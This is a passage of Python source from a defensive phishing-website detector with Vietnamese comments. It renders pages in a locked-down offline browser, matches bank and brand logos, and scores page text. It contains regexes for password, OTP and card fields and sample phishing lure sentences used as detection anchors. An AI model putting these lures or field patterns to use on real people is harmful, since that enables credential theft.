    if l2 is not None and not l2.has_web_data:
        return "unverified"
    if score >= threshold:
        return "high"
    if score >= WARNING_THRESHOLD:
        return "review"
    if l2 is not None and (
        p1 >= threshold or (l2.layer2_ml_prob is not None and l2.layer2_ml_prob >= threshold)
        or l2.layer2_rule_risk >= 0.60 or l2.hard_security_alert
        or l2.ssl_valid is False
    ):
        return "review"
    return "low"

#==================================================================================================
# PHẦN 4 — ĐỊNH TUYẾN KIỂM TRA SÂU CÓ ĐIỀU KIỆN
# Tệp gốc: src/decision.py (61 dòng)
#==================================================================================================
"""Run the URL and static web models once, then request extra evidence selectively."""
# [đã khai báo ở đầu tệp] from __future__ import annotations

from dataclasses import dataclass
from typing import Literal

from src import layer2_inspector as web, layer3

Mode = Literal["auto", "url", "static", "full"]


@dataclass
class Decision:
    base: float
    score: float
    level: str
    reasons: list[str]
    evidence: layer3.Evidence | None


def deep_check_reasons(p1: float, report: web.Layer2Report, base: float, threshold: float) -> list[str]:
    if not report.has_web_data:
        return []
    reasons = []
    p2 = report.layer2_ml_prob
    if p2 is not None and (p1 >= threshold) != (p2 >= threshold):
        reasons.append("Điểm URL và điểm web nằm ở hai phía của ngưỡng cảnh báo.")
    if report.brand_title_mismatch or report.typosquat_similarity >= .76:
        reasons.append("Tên miền hoặc tiêu đề có dấu hiệu mạo danh thương hiệu.")
    if report.has_password_form or report.has_sensitive_input or report.sensitive_request:
        reasons.append("Trang có ô nhập hoặc yêu cầu liên quan đến mật khẩu, OTP hay thẻ.")
    if web.WARNING_THRESHOLD <= base < threshold:
        reasons.append("Điểm tổng hợp nằm trong vùng cần xem xét.")
    elif not reasons and web.verdict_level(base, p1, report, threshold) == "review":
        reasons.append("Có cảnh báo bảo mật cần đối chiếu với nội dung trang.")
    return reasons


def decide(p1: float, report: web.Layer2Report | None, meta_model=None,
           threshold: float = web.DEFAULT_THRESHOLD, mode: Mode = "auto") -> Decision:
    """Consume the temporary HTML even when rendering is skipped or fails."""
    try:
        base = web.combine_two_layers(p1, report, meta_model)
        if report is None or not report.has_web_data:
            return Decision(base, base, web.verdict_level(base, p1, report, threshold), [], None)

        reasons = deep_check_reasons(p1, report, base, threshold)
        if mode == "full" and not reasons:
            reasons.append("Bạn đã chọn luôn kiểm tra sâu.")
        evidence = None
        if reasons and mode in ("auto", "full"):
            # Automatic runs stay offline after the original HTML request.
            evidence = layer3.inspect_layer3(report, p1, base, threshold, fetch_assets=mode == "full")
        score = evidence.score if evidence and not evidence.error else base
        level = web.verdict_level(score, p1, report, threshold)
        if level == "low" and evidence and (evidence.error or evidence.semantic is None):
            level = "review"
        return Decision(base, score, level, reasons, evidence)
    finally:
        if report is not None:
            report.snapshot_html = ""

#==================================================================================================
# PHẦN 5 — TẢI TÀI NGUYÊN & ĐỐI CHIẾU CHỮ KÝ HÌNH ẢNH (TẦNG 3 VISUAL)
# Tệp gốc: src/visual.py (174 dòng)
#==================================================================================================
"""Bounded static assets, isolated rendering and local visual signatures."""
# [đã khai báo ở đầu tệp] from __future__ import annotations

import base64
from concurrent.futures import ThreadPoolExecutor
from functools import lru_cache
from html.parser import HTMLParser
from io import BytesIO
import ipaddress
import json
from pathlib import Path
import socket
import subprocess
import sys
from urllib.parse import urldefrag, urljoin, urlsplit

import numpy as np
from PIL import Image, ImageOps
import urllib3

try:
    import certifi as _certifi
except ImportError:
    _certifi = None

from src.layer2_inspector import _check_dns

REF = Path(__file__).resolve().parents[1] / "models" / "brand_signatures.json"
LIMIT = 480_000
KINDS = {"script": ("text/javascript", "application/javascript"),
         "image": ("image/jpeg", "image/png", "image/svg+xml", "image/webp", "image/gif"),
         "stylesheet": ("text/css",)}


class Sources(HTMLParser):
    def __init__(self):
        super().__init__()
        self.items = []

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag in ("script", "img") and a.get("src"):
            self.items.append(("image" if tag == "img" else "script", a["src"]))
        if tag == "link" and "stylesheet" in (a.get("rel") or "").lower() and a.get("href"):
            self.items.append(("stylesheet", a["href"]))


def candidates(url, html):
    base = urlsplit(url)
    if base.scheme != "https" or base.port not in (None, 443) or base.username is not None:
        return {}
    parser = Sources()
    parser.feed(html)
    budget = {"script": 3, "stylesheet": 3, "image": 6}
    result = {}
    for kind, src in parser.items:
        if not budget[kind] or len(src) > 2048 or "\\" in src:
            continue
        try:
            key = urldefrag(urljoin(url, src)).url
            part = urlsplit(key)
            if (part.scheme, part.netloc) != ("https", base.netloc) or key in result:
                continue
        except ValueError:
            continue
        result[key] = kind
        budget[kind] -= 1
    return result


def assets_for(url, html):
    """Fetch once, only static GETs to the original HTTPS origin. No cookies/redirects."""
    items = candidates(url, html)
    if not items:
        return {}
    host = urlsplit(url).hostname
    ip_str, is_private = _check_dns(host or "")
    if not ip_str or is_private:
        return {}
    pool_kwargs = {"server_hostname": host, "assert_hostname": host, "cert_reqs": "CERT_REQUIRED", "maxsize": 6}
    if _certifi is not None:
        pool_kwargs["ca_certs"] = _certifi.where()
    pool = urllib3.HTTPSConnectionPool(ip_str, **pool_kwargs)

    def fetch(key):
        part = urlsplit(key)
        if not part.path.startswith("/") or part.path.startswith("//"):
            return None
        try:
            with pool.urlopen("GET", part.path + ("?" + part.query if part.query else ""),
                              headers={"Host": host, "Accept-Encoding": "identity"},
                              timeout=urllib3.Timeout(connect=1.5, read=1.8), retries=False,
                              preload_content=False, redirect=False) as resp:
                mime = resp.headers.get("Content-Type", "").split(";")[0].strip().lower()
                if (resp.status != 200 or mime not in KINDS[items[key]]
                        or resp.headers.get("Content-Encoding", "identity") != "identity"):
                    return None
                raw = resp.read(LIMIT + 1, decode_content=False)
                if 0 < len(raw) <= LIMIT:
                    return [items[key], mime, base64.b64encode(raw).decode("ascii")]
        except (OSError, ValueError, urllib3.exceptions.HTTPError):
            return None

    try:
        with ThreadPoolExecutor(6) as executor:
            return {k: v for k, v in zip(items, executor.map(fetch, items)) if v}
    finally:
        pool.close()


def snapshot(url, html, *, fetch_assets=False):
    assets = assets_for(url, html) if fetch_assets else {}
    data = json.dumps({"html": html, "url": url, "assets": assets}).encode()
    proc = subprocess.run([sys.executable, "-B", "-I", str(Path(__file__).with_name("render_worker.py"))],
                          input=data, capture_output=True, timeout=22, check=True)
    result = json.loads(proc.stdout)
    if "error" in result:
        raise RuntimeError(result["error"])
    result["png"] = base64.b64decode(result["png"])
    result["assets"] = len(assets)
    return result


def signature(image, size=(24, 16)):
    gray = ImageOps.grayscale(image).resize(size, Image.Resampling.LANCZOS)
    arr = np.asarray(gray, dtype=float).ravel()
    if arr.std() < 12 or np.unique(arr).size < 8:
        return None
    # Retain a coarse binary shape, without storing the source image or page.
    bits = arr < arr.mean()
    if min(bits.mean(), 1-bits.mean()) < .08:
        return None
    return np.packbits(bits).tobytes().hex()


def descriptors(view):
    screen = Image.open(BytesIO(view["png"])).convert("RGB")
    logos = []
    for item in view["graphics"]:
        x, y, width, height = item["box"]
        crop = screen.crop((x, y, x + width, y + height))
        code = signature(crop)
        if code:
            logos.append({"shape": code, "ratio": round(width/height, 2), "box": item["box"]})
    return logos, signature(screen, (32, 24))


def similarity(one, two):
    if not one or not two or len(one) != len(two):
        return 0.
    a, b = int(one, 16), int(two, 16)
    # Compare both foreground and background to avoid high matches on whitespace.
    n = len(one)*4
    diff = (a ^ b).bit_count()
    mass = a.bit_count()+b.bit_count()
    return 1 - diff / max(1, min(mass, 2*n-mass))


@lru_cache(maxsize=4)
def _load_brand_refs(mtime_ns: int) -> dict:
    return json.loads(REF.read_text(encoding="utf-8"))


def identify(view):
    logos, layout = descriptors(view)
    found = {}
    if REF.exists():
        for brand, ref in _load_brand_refs(REF.stat().st_mtime_ns).items():
            best = max((similarity(x["shape"], y["shape"]) for x in logos for y in ref["logos"]
                        if y.get("ratio", 0) > 0 and .78 <= x["ratio"]/y["ratio"] <= 1.28), default=0.)
            page = similarity(layout, ref["layout"])
            if best >= .90 or page >= .96:
                found[brand] = (best, page)
    return found

#==================================================================================================
# PHẦN 6 — TRÌNH DỰNG CHROMIUM NGOẠI TUYẾN CHỐNG PROTOTYPE POLLUTION (TẦNG 3 WORKER)
# Tệp gốc: src/render_worker.py (168 dòng)
#==================================================================================================
"""Short-lived Chromium worker. Render only bytes supplied by the parent."""
import base64
import json
import os
import secrets
import sys
from threading import Timer
from urllib.parse import urldefrag

from playwright.sync_api import sync_playwright, Error

CSP = ("sandbox allow-scripts; default-src 'none'; script-src 'unsafe-inline' https:; "
       "style-src 'unsafe-inline' https:; img-src data: https:; form-action 'none'; "
       "object-src 'none'; connect-src 'none'; frame-src 'none'; worker-src 'none'; base-uri 'none'")

# Capture native DOM APIs before any untrusted page script runs so inline JS
# cannot spoof querySelectorAll, innerText, getBoundingClientRect, or RegExp.
INIT_HOOK_TEMPLATE = r"""(() => {
  const call = Function.prototype.call;
  const qsa = Document.prototype.querySelectorAll;
  const rect = Element.prototype.getBoundingClientRect;
  const getAttr = Element.prototype.getAttribute;
  const styleOf = window.getComputedStyle;
  const round = Math.round;
  const reTest = RegExp.prototype.test;
  const strSlice = String.prototype.slice;
  const getInnerText = Object.getOwnPropertyDescriptor(HTMLElement.prototype, 'innerText')?.get;
  const getInputType = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'type')?.get;
  const getInputName = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'name')?.get;
  const getInputPlaceholder = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'placeholder')?.get;
  const getInputAuto = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'autocomplete')?.get;
  const getInputForm = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'form')?.get;
  const getElId = Object.getOwnPropertyDescriptor(Element.prototype, 'id')?.get;
  const getFormAction = Object.getOwnPropertyDescriptor(HTMLFormElement.prototype, 'action')?.get;
  const sensitiveRe = /pass(?:word|wd|code)|pwd|mật\s*khẩu|pin[-_ ]?code|otp|one[-_ ]?time[-_ ]?code|cc-number|cc-csc|card[-_ ]?(?:number|no)|cvv|cvc|security.code|verification.code|mã xác (?:thực|minh)|số thẻ/i;
  const logoRe = /logo|wordmark/i;

  const isVisible = e => {
    const b = call.call(rect, e), s = styleOf(e);
    return b.width > 2 && b.height > 2 && s.visibility === 'visible' && +s.opacity > 0;
  };

  const collect = () => {
    const rawInputs = call.call(qsa, document, 'input');
    const sensitive = [];
    const actions = [];
    const maxInputs = rawInputs.length < 150 ? rawInputs.length : 150;
    for (let i = 0; i < maxInputs; i++) {
      const e = rawInputs[i];
      if (!isVisible(e)) continue;
      const typ = getInputType ? call.call(getInputType, e) : '';
      const meta = [
        getInputName ? call.call(getInputName, e) : '',
        getInputPlaceholder ? call.call(getInputPlaceholder, e) : '',
        getInputAuto ? call.call(getInputAuto, e) : '',
        getElId ? call.call(getElId, e) : '',
        call.call(getAttr, e, 'aria-label') || '',
      ].join(' ');
      if (typ === 'password' || call.call(reTest, sensitiveRe, meta)) {
        sensitive.push(e);
        if (actions.length < 10) {
          const frm = getInputForm ? call.call(getInputForm, e) : null;
          actions.push(frm && getFormAction ? (call.call(getFormAction, frm) || '') : '');
        }
      }
    }

    const rawGraphics = call.call(qsa, document, 'img,svg,canvas,[class*="logo" i]');
    const graphics = [];
    const maxGraphics = rawGraphics.length < 180 ? rawGraphics.length : 180;
    for (let i = 0; i < maxGraphics; i++) {
      const e = rawGraphics[i];
      if (!isVisible(e)) continue;
      const b = call.call(rect, e);
      const x = round(b.x), y = round(b.y), w = round(b.width), h = round(b.height);
      if (x >= 0 && y >= 0 && y < 440 && w >= 24 && w < 540 && h >= 18 && h < 240 && x + w <= 1280 && y + h <= 800) {
        const name = [
          call.call(getAttr, e, 'alt') || '',
          getElId ? call.call(getElId, e) : '',
          call.call(getAttr, e, 'class') || '',
          call.call(getAttr, e, 'aria-label') || '',
        ].join(' ');
        graphics.push({box: [x, y, w, h], logo: call.call(reTest, logoRe, name)});
      }
    }
    graphics.sort((a, b) => (+b.logo) - (+a.logo));
    if (graphics.length > 18) graphics.length = 18;

    const bodyText = document.body && getInnerText ? (call.call(getInnerText, document.body) || '') : '';
    return {
      text: call.call(strSlice, bodyText, 0, 64000),
      sensitive: sensitive.length,
      graphics,
      actions,
    };
  };

  Object.defineProperty(window, "__TOKEN__", {
    value: Object.freeze(collect),
    writable: false,
    configurable: false,
    enumerable: false,
  });
})();"""


def render(data):
    with sync_playwright() as p:
        for channel in ("chrome", "msedge", None):
            try:
                browser = p.chromium.launch(
                    channel=channel, chromium_sandbox=True, headless=True, timeout=4500,
                    args=["--disable-background-networking", "--disable-extensions",
                          "--host-resolver-rules=MAP * ~NOTFOUND", "--disable-quic",
                          "--force-webrtc-ip-handling-policy=disable_non_proxied_udp"])
                break
            except Error:
                if channel is None:
                    raise
        try:
            context = browser.new_context(
                viewport={"width": 1280, "height": 800}, service_workers="block",
                accept_downloads=False, offline=True, permissions=[], reduced_motion="reduce")
            page = context.new_page()
            page.set_default_timeout(3500)
            served = False

            def reply(route):
                nonlocal served
                request = route.request
                url = urldefrag(request.url).url
                if not served and request.resource_type == "document" and request.frame == page.main_frame:
                    served = True
                    return route.fulfill(status=200, content_type="text/html; charset=utf-8",
                                         headers={"Content-Security-Policy": CSP},
                                         body=data["html"])
                asset = data["assets"].get(url)
                if asset and request.resource_type == asset[0] and request.method == "GET":
                    return route.fulfill(content_type=asset[1], body=base64.b64decode(asset[2]))
                return route.abort()

            token = "__pt_snap_" + secrets.token_hex(12)
            page.add_init_script(INIT_HOOK_TEMPLATE.replace("__TOKEN__", token))
            context.route("**/*", reply)
            page.goto(data["url"], wait_until="domcontentloaded")
            page.wait_for_timeout(550)
            result = page.evaluate(f"() => window['{token}']()")
            # Catch delayed DOM-injection phishing kits (e.g., setTimeout > 550ms)
            if not result.get("sensitive") and len((result.get("text") or "").strip()) < 300:
                page.wait_for_timeout(700)
                result = page.evaluate(f"() => window['{token}']()")
            result["png"] = base64.b64encode(page.screenshot(timeout=2600)).decode("ascii")
            return result
        finally:
            browser.close()


if __name__ == "__main__":
    # A stalled script can block page.evaluate beyond Playwright's normal timeouts.
    deadline = Timer(18, os._exit, args=(124,))
    deadline.daemon = True
    deadline.start()
    try:
        print(json.dumps(render(json.loads(sys.stdin.buffer.read()))))
    except Exception as exc:
        print(json.dumps({"error": type(exc).__name__ + ": " + str(exc).splitlines()[0][:120]}))
    finally:
        deadline.cancel()

#==================================================================================================
# PHẦN 7 — PHÂN TÍCH NGỮ NGHĨA MINILM ONNX & TỔNG HỢP BẰNG CHỨNG (TẦNG 3)
# Tệp gốc: src/layer3.py (232 dòng)
#==================================================================================================
"""Conditional visual and text evidence. No direct requests to an inference service."""
# [đã khai báo ở đầu tệp] from __future__ import annotations

from dataclasses import dataclass, field
from functools import lru_cache
import json
import math
from pathlib import Path
import re
from urllib.parse import urlsplit

import numpy as np

from src.layer2_inspector import (Layer2Report, WARNING_THRESHOLD, _SENSITIVE_PROMPT,
                                  _is_shared_free_hosting, external_destination)
from src.visual import snapshot, identify

MODELS = Path(__file__).resolve().parents[1] / "models"
DOMAINS = {
    "vietcombank": ("vietcombank.com.vn",),
    "bidv": ("bidv.com.vn",),
    "techcombank": ("techcombank.com", "techcombank.com.vn"),
    "mbbank": ("mbbank.com.vn",),
    "vietinbank": ("vietinbank.vn",),
    "acb": ("acb.com.vn",),
    "vpbank": ("vpbank.com.vn",),
    "momo": ("momo.vn",),
    "zalopay": ("zalopay.vn",),
    "vnpay": ("vnpay.vn",),
    "google": (
        "google.com", "google.com.vn", "google.co.uk", "google.co.jp", "google.co.in",
        "google.com.au", "google.com.sg", "google.de", "google.fr", "google.ca",
        "google.co.kr", "google.com.tw", "google.com.br", "deepmind.google",
    ),
    "github": ("github.com",),
    "python": ("python.org",),
    "microsoft": ("microsoft.com", "live.com"),
    "apple": ("apple.com", "icloud.com"),
    "paypal": ("paypal.com",),
    "wikipedia": ("wikipedia.org",),
    "pypi": ("pypi.org",),
}
# Examples of intent, not a labelled training set or a probability calibration.
RISK = (
    "Yêu cầu cung cấp mật khẩu và mã OTP để tránh bị khóa tài khoản.",
    "Xác minh danh tính ngay lập tức nếu không tài khoản sẽ bị đình chỉ.",
    "Yêu cầu nhập mã thẻ ngân hàng hoặc mã bảo mật để nhận thưởng.",
    "Please verify your account immediately to avoid suspension.",
    "Enter your password and verification code to unlock your account.",
    "Submit your card details to claim your prize.",
)
CONTROL = (
    "Không cung cấp mật khẩu và mã OTP cho bất kỳ ai. Cảnh giác lừa đảo.",
    "Hướng dẫn bảo vệ tài khoản, đổi mật khẩu và phòng chống lừa đảo.",
    "Đăng nhập vào tài khoản của bạn. Quên mật khẩu?",
    "Never share your password or one-time code with anyone.",
    "How to spot scams and protect your account.",
    "Sign in to your account. Forgot your password?",
)
BLOCKED = re.compile(r"appears to be from an automated process|verify you are human|"
                     r"checking your browser|enable javascript and cookies to continue|"
                     r"access denied|xác minh bạn là con người", re.I)


@lru_cache(maxsize=1)
def encoder():
    import onnxruntime as ort
    from tokenizers import Tokenizer

    directory = MODELS / "minilm"
    tok = Tokenizer.from_file(str(directory / "tokenizer.json"))
    tok.enable_truncation(max_length=128)
    tok.enable_padding(pad_id=1, pad_token="<pad>")
    opts = ort.SessionOptions()
    opts.intra_op_num_threads = 2
    session = ort.InferenceSession(str(directory / "model_quint8_avx2.onnx"), opts,
                                   providers=["CPUExecutionProvider"])

    def embed(texts):
        tokens = tok.encode_batch(list(texts))
        ids = np.array([row.ids for row in tokens], dtype=np.int64)
        mask = np.array([row.attention_mask for row in tokens], dtype=np.int64)
        hidden = session.run(None, {"input_ids": ids, "attention_mask": mask,
                                    "token_type_ids": np.zeros_like(ids)})[0]
        vec = (hidden * mask[:, :, None]).sum(axis=1)
        return vec / np.maximum(np.linalg.norm(vec, axis=1, keepdims=True), 1e-9)
    return embed, embed(RISK + CONTROL)


_GUIDANCE = re.compile(
    r"(?:cảnh báo|đề phòng|nhận diện).{0,55}(?:chiêu trò|thủ đoạn|lừa đảo|giả mạo)"
    r"|(?:nếu|khi).{0,45}(?:sai|thất bại)\s+(?:quá\s+)?\d+\s+lần", re.I)
_THREAT = re.compile(r"khóa|khoá|tạm ngưng|đình chỉ|vô hiệu hóa|suspend|lockout|blocked|disabled", re.I)
_NEGATED = re.compile(r"(?:không|đừng|chớ|tuyệt đối không|never|do not|don't)(?: bao giờ| được| nên)?\s*$", re.I)
_CUE = re.compile(r"otp|mật khẩu|xác (?:minh|thực)|verify|password|đình chỉ|suspend|khóa|khoá", re.I)


def direct_pressure(text):
    # Scope negation to the actual request, not a warning elsewhere on the page.
    for m in _SENSITIVE_PROMPT.finditer(text):
        start = max(text.rfind(c, 0, m.start()) for c in ".!?\n") + 1
        sentence = re.split(r"[.!?\n]", text[start:m.end()+130], maxsplit=1)[0]
        if _GUIDANCE.search(sentence):
            continue
        before = text[max(0, m.start()-60):m.start()]
        if _NEGATED.search(before) or re.search(r"(lừa đảo|giả mạo|scammers?)\s+(?:yêu cầu|ask)\s*(?:bạn|you to)?\s*$", before, re.I):
            continue
        if _THREAT.search(text[max(0,m.start()-130):m.end()+130]):
            return True
    return False


def intent(text):
    lines = [s.strip() for s in re.split(r"[\n.!?]+", text) if len(s.strip()) >= 5]
    if not lines:
        return 0., False
    embed, anchors = encoder()
    chunks = list(dict.fromkeys(line[i:i+300] for line in lines for i in range(0, len(line), 240)))
    if len(chunks) <= 64:
        samples = chunks
    else:
        # Screen the whole page for instructions, then spread the encoder budget
        # across cue-bearing passages AND the full range of positions.
        cues = [s for s in chunks if _CUE.search(s)]
        def evenly(seq, n):
            return [seq[i] for i in np.linspace(0,len(seq)-1,min(n,len(seq)),dtype=int)]
        samples = list(dict.fromkeys(evenly(cues, 40) + evenly(chunks, 64-min(40,len(cues)))))
    sim = np.vstack([embed(samples[i:i+8]) @ anchors.T for i in range(0,len(samples),8)])
    risk = sim[:, :len(RISK)].max(axis=1)
    neutral = sim[:, len(RISK):].max(axis=1)
    # A deadline plus a threatened consequence is stronger than urgency alone.
    pressure = np.array([bool(re.search(r"\b(ngay|lập tức|immediately|now)\b", s, re.I)
                              and re.search(r"khóa|tạm ngưng|đình chỉ|suspend|lockout", s, re.I))
                         for s in samples])
    guidance = np.array([bool(re.search(r"cảnh báo lừa đảo|cảnh giác|không (?:bao giờ )?(?:chia sẻ|cung cấp)"
                                        r"|never (?:share|give)|beware of|scam alert", s, re.I)
                              or _GUIDANCE.search(s))
                         for s in samples])
    triggered = (risk >= .64) & (risk - neutral >= np.where(pressure, .04, .08)) & ~guidance
    return float(risk[triggered].max() if triggered.any() else risk.max()), bool(triggered.any() or direct_pressure(text))


@dataclass
class Evidence:
    score: float
    error: str = ""
    signals: list[str] = field(default_factory=list)
    png: bytes = field(default=b"", repr=False)
    assets: int = 0
    sensitive: int = 0
    chars: int = 0
    semantic: float | None = None
    fused: float | None = None


@lru_cache(maxsize=4)
def _load_fusion_record(mtime_ns: int) -> dict:
    return json.loads((MODELS / "layer3_fusion.json").read_text(encoding="utf-8"))


def fusion(p1, report):
    path = MODELS / "layer3_fusion.json"
    record = _load_fusion_record(path.stat().st_mtime_ns)
    values = (p1, report.layer2_ml_prob, report.layer2_rule_risk)
    logit = record["intercept"] + np.dot(record["coefficients"], values)
    return 1 / (1 + math.exp(-logit))


def assess(view, report, p1, base, threshold):
    result = Evidence(base, png=view["png"], assets=view["assets"],
                      sensitive=view["sensitive"], chars=len(view["text"].strip()))
    if BLOCKED.search(view["text"][:1200]) or not (result.chars or result.sensitive):
        result.error = "Trang trống hoặc đang chặn truy cập tự động."
        return result
    parsed = urlsplit(report.final_url or report.url)
    host = (parsed.hostname or "").lower().rstrip(".")
    found = identify(view)
    foreign = False
    official = False
    for brand, (logo, layout) in found.items():
        matched = any(host == d or host.endswith("." + d) for d in DOMAINS[brand])
        foreign |= not matched
        official |= matched
        fmt = "logo" if logo >= .90 else "bố cục"
        result.signals.append(f"Khớp {fmt} {brand} ({max(logo,layout):.0%}). " +
                              ("Tên miền nằm trong danh sách đối chiếu." if matched else
                               "Tên miền ngoài danh sách đối chiếu."))
    if not found:
        result.signals.append("Không khớp mẫu hình ảnh nào trong thư viện hiện có.")
    try:
        result.semantic, urgent = intent(view["text"])
    except Exception as exc:
        urgent = direct_pressure(view["text"])
        result.signals.append(f"MiniLM không khả dụng ({type(exc).__name__}). Kiểm tra scripts/setup_layer3.py.")
    if urgent:
        result.signals.append("Nội dung gần với yêu cầu xác minh gấp hoặc cung cấp thông tin nhạy cảm.")
    external = any(external_destination(report.final_url or report.url, a) for a in view["actions"] if a)
    if external:
        result.signals.append("Biểu mẫu có ô nhạy cảm trỏ đến tên miền đăng ký khác.")
    if result.sensitive:
        result.signals.append(f"Thấy {result.sensitive} ô mật khẩu, mã xác thực hoặc thông tin thẻ.")
    if report.layer2_ml_prob is not None and (MODELS / "layer3_fusion.json").exists():
        result.fused = fusion(p1, report)

    # Reweight only when there is corroboration. Never clear an existing hard alert.
    score = base
    if result.sensitive and (urgent or foreign or external):
        score = max(base, .80, result.fused or 0.)
        result.signals.append("Nâng cảnh báo vì có ô nhạy cảm kèm dấu hiệu bất thường.")
    elif urgent or (foreign and any(v[1] >= .96 for v in found.values())):
        score = max(base, WARNING_THRESHOLD)
    elif (official and not foreign and not result.sensitive and result.semantic is not None
          and parsed.scheme == "https" and report.ssl_valid is True
          and host.removeprefix("www.") == (report.hostname or "").lower().rstrip(".").removeprefix("www.")
          and not report.hard_security_alert and not _is_shared_free_hosting(host)
          and report.layer2_rule_risk < .35 and result.fused is not None and base < threshold):
        score = min(base, max(report.layer2_ml_prob, (base + result.fused) / 2))
        if score < base:
            result.signals.append("Giảm điểm nhờ mẫu hình khớp tên miền và mô hình tổng hợp đồng thuận.")
    result.score = round(score, 4) if score != base else base
    return result


def inspect_layer3(report: Layer2Report, p1: float, base: float, threshold: float,
                   *, fetch_assets=True) -> Evidence:
    if not report.has_web_data or not report.snapshot_html:
        return Evidence(base, error="Không có HTML hợp lệ để dựng trang.")
    try:
        view = snapshot(report.final_url or report.url, report.snapshot_html, fetch_assets=fetch_assets)
        return assess(view, report, p1, base, threshold)
    except Exception as exc:
        return Evidence(base, error=f"Không thể phân tích bản dựng ({type(exc).__name__}).")

#==================================================================================================
# PHẦN 8 — VÒNG LẶP PHẢN HỒI ACTIVE LEARNING & XÁC THỰC SHA-256 MÔ HÌNH
# Tệp gốc: src/feedback_pipeline.py (165 dòng)
#==================================================================================================
"""Active-learning feedback queue and SHA-256 model integrity verification."""
# [đã khai báo ở đầu tệp] from __future__ import annotations

from datetime import datetime
from hashlib import sha256
import json
import os
from pathlib import Path
import threading
from typing import Iterable

import joblib
import pandas as pd

ROOT = Path(__file__).resolve().parents[1]
DEFAULT_FEEDBACK_PATH = ROOT / "data/feedback_urls.csv"
DEFAULT_MANIFEST_PATH = ROOT / "models/model_manifest.json"
MODEL_FILENAMES: tuple[str, ...] = (
    "phishing_detector.joblib",
    "layer2_detector.joblib",
    "meta_stacker.joblib",
)
_FEEDBACK_LOCK = threading.Lock()


def compute_sha256(path: Path) -> str:
    h = sha256()
    with path.open("rb") as f:
        for chunk in iter(lambda: f.read(1024 * 1024), b""):
            h.update(chunk)
    return h.hexdigest()


def write_model_manifest(
    model_dir: Path = ROOT / "models",
    policy_version: str = "web-evidence-v4",
    filenames: Iterable[str] = MODEL_FILENAMES,
) -> dict:
    """Compute and persist SHA-256 checksums for all serialized .joblib models."""
    files: dict[str, dict] = {}
    for fname in filenames:
        p = model_dir / fname
        if p.exists():
            files[fname] = {
                "sha256": compute_sha256(p),
                "size_bytes": int(p.stat().st_size),
            }
    manifest = {
        "policy_version": policy_version,
        "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        "files": files,
    }
    manifest_path = model_dir / "model_manifest.json"
    tmp = manifest_path.with_suffix(".json.tmp")
    tmp.write_text(json.dumps(manifest, indent=2, ensure_ascii=False), encoding="utf-8")
    os.replace(tmp, manifest_path)
    return manifest


def verify_model_integrity(model_path: Path, manifest_path: Path | None = None) -> tuple[bool, str]:
    """Verify SHA-256 digest of a .joblib file against model_manifest.json before deserialization."""
    if not model_path.exists():
        return False, f"Không tìm thấy tệp mô hình: {model_path.name}"
    mpath = manifest_path or (model_path.parent / "model_manifest.json")
    if not mpath.exists():
        return True, "Chưa có tệp model_manifest.json (bỏ qua kiểm tra chữ ký)."
    try:
        manifest = json.loads(mpath.read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError) as exc:
        return False, f"Lỗi đọc model_manifest.json: {exc}"
    entry = manifest.get("files", {}).get(model_path.name)
    if not entry:
        return False, f"Tệp {model_path.name} không có trong model_manifest.json."
    actual = compute_sha256(model_path)
    if actual != entry.get("sha256"):
        return False, (
            f"Cảnh báo toàn vẹn SHA-256: {model_path.name} không khớp chữ ký lưu trong manifest. "
            "Từ chối giải tuần tự pickle để tránh mã độc."
        )
    return True, "SHA-256 hợp lệ"


def safe_load_joblib(model_path: Path, manifest_path: Path | None = None):
    """Verify SHA-256 integrity before calling joblib.load()."""
    ok, msg = verify_model_integrity(model_path, manifest_path)
    if not ok:
        raise ValueError(msg)
    return joblib.load(model_path)


def _normalize_feedback_df(df: pd.DataFrame) -> pd.DataFrame:
    out = df.copy()
    if "source" not in out.columns:
        out["source"] = "unknown"
    if "status" not in out.columns:
        # Curated seeds (tranco, openphish, phishing_database) default to 'curated';
        # user UI submissions enter as 'pending' until explicitly approved.
        out["status"] = out["source"].map(lambda s: "pending" if s == "user_feedback" else "curated")
    else:
        out["status"] = out["status"].fillna(
            out["source"].map(lambda s: "pending" if s == "user_feedback" else "curated")
        )
    if "saved_at" not in out.columns:
        out["saved_at"] = ""
    return out[["url", "sub_type", "source", "status", "saved_at"]]


def load_feedback_df(path: Path = DEFAULT_FEEDBACK_PATH) -> pd.DataFrame:
    if not path.exists():
        return pd.DataFrame(columns=["url", "sub_type", "source", "status", "saved_at"])
    return _normalize_feedback_df(pd.read_csv(path))


def _atomic_write_csv(df: pd.DataFrame, path: Path) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    tmp = path.with_suffix(".csv.tmp")
    df.to_csv(tmp, index=False)
    os.replace(tmp, path)


def add_user_feedback(url: str, sub_type: str, path: Path = DEFAULT_FEEDBACK_PATH) -> int:
    """Queue a user-submitted label as status='pending' without overwriting curated seeds."""
    clean_sub = sub_type.strip().lower()
    if clean_sub not in {"benign", "phishing", "defacement", "malware"}:
        raise ValueError(f"Nhãn không hợp lệ: {sub_type}")
    new_row = pd.DataFrame(
        [
            {
                "url": url.strip(),
                "sub_type": clean_sub,
                "source": "user_feedback",
                "status": "pending",
                "saved_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            }
        ]
    )
    with _FEEDBACK_LOCK:
        old = load_feedback_df(path)
        curated = old[old["source"] != "user_feedback"]
        user_rows = pd.concat([old[old["source"] == "user_feedback"], new_row], ignore_index=True)
        user_rows = user_rows.drop_duplicates(subset=["url"], keep="last")
        merged = pd.concat([curated, user_rows], ignore_index=True)
        _atomic_write_csv(merged, path)
        return len(merged)


def update_feedback_status(url: str, status: str, path: Path = DEFAULT_FEEDBACK_PATH) -> bool:
    """Approve or reject a user_feedback item for active-learning retraining."""
    if status not in {"pending", "approved", "rejected"}:
        raise ValueError(f"Trạng thái không hợp lệ: {status}")
    with _FEEDBACK_LOCK:
        df = load_feedback_df(path)
        mask = (df["source"] == "user_feedback") & (df["url"] == url.strip())
        if not mask.any():
            return False
        df.loc[mask, "status"] = status
        _atomic_write_csv(df, path)
        return True


def get_approved_user_feedback(path: Path = DEFAULT_FEEDBACK_PATH) -> pd.DataFrame:
    """Return only explicitly approved user_feedback rows ready for retraining."""
